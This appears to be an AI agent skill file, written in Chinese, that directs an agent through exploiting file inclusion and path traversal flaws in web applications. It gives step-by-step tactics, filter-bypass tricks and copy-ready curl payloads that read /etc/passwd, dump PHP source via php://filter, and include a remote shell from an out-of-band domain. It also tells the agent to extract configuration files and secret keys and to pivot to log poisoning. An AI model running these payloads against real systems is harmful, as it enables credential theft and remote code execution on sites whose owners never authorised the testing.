---
name: rift-lfi
description: 文件包含与读取：LFI/RFI、路径穿越、伪协议、日志投毒与临时文件。参数像文件路径/模板名/语言包，或存在下载、预览、包含类功能时。不用：上传解析（用 rift-access）、SSRF。
metadata:
  author: wzzbl
  parent: rift-web
  tags: [rift, leaf, rift-web]
  keys: ["LFI", "RFI", "文件包含", "路径穿越", "伪协议", "日志投毒"]
---

# rift-lfi · 文件包含与读取

LFI/RFI、路径穿越、伪协议、日志投毒与临时文件。

**父技能**：`rift-web`　｜　**关键词**：LFI、RFI、文件包含、路径穿越、伪协议、日志投毒

## 作业四步

1. **定位** —— 先判包含还是读取：改路径看报错，试绝对路径与穿越。
2. **最小动作** —— 读取优先（php://filter、/proc/self），包含再找落地：日志、临时文件、上传。
3. **判定** —— 交路径/协议、读到的内容或执行证据、可利用条件（日志路径/临时目录）。
4. **换路** —— 主路两三次没有增量就换入口：换工具 / 换参数 / 换编码 / 换面；把排除项写进结论。

## 决策表

| 现象 | 类型 | 下一步 |
| --- | --- | --- |
| 改路径报错含文件系统 | 本地包含/读取 | 试绝对路径与穿越 |
| 参数像语言/模板名 | 本地包含 | 换语言包路径、伪协议 |
| 报错含 `include_path` | PHP | `php://filter` 读源码 |
| 可直接包含远程 URL | RFI | 托管 shell，验证执行 |
| 只能读不能包含 | 路径穿越 | 读配置/密钥/源码 |

## 最小可执行串

```bash
# 路径穿越
curl -sS 'TARGET/ENDPOINT?PARAM=../../../../etc/passwd'
curl -sS 'TARGET/ENDPOINT?PARAM=....//....//etc/passwd'
curl -sS 'TARGET/ENDPOINT?PARAM=%2e%2e%2f%2e%2e%2fetc%2fpasswd'

# PHP 伪协议读源码
curl -sS 'TARGET/ENDPOINT?PARAM=php://filter/convert.base64-encode/resource=index.php'

# 远程包含（RFI）
curl -sS 'TARGET/ENDPOINT?PARAM=http://OAST_DOMAIN/shell.txt'
```

## 判据

- `hit`：读到目标文件内容（配置/密钥/源码），或包含后命令执行
- 源码读取：base64 解码后有可读代码
- 假点：路径被规范化后回到原文件；只返回错误页
- 包含执行：请求回连/命令输出，不是仅返回源码

## 失败分支

| 现象 | 下一步 |
| --- | --- |
| 穿越被过滤 | 双重编码、`....//`、`..%2f`、绝对路径 |
| 后缀被追加 | 截断（`%00` 旧版）、伪协议、包含日志 |
| 无文件可读 | 转日志投毒/临时文件上传（见 `log-poison.md`） |
| RFI 关闭 | 只做本地读取，找可写文件 |

## 参数

| 占位符 | 含义 |
| --- | --- |
| `TARGET` | 目标地址或主机（fixture） |
| `ENDPOINT` | 接口路径 |
| `PARAM` | 参数名 |
| `WEBROOT` | Web 根目录或可写落点 |

## 引用

正文只留决策与判据；细节按需 Read，不进常驻上下文。

- `references/wrappers.md`
- `references/log-poison.md`

## 交付

可执行产物 + 判据：命令/请求可复现，命中与假点各给一条。

当前:对象 / 结果 / 下一步
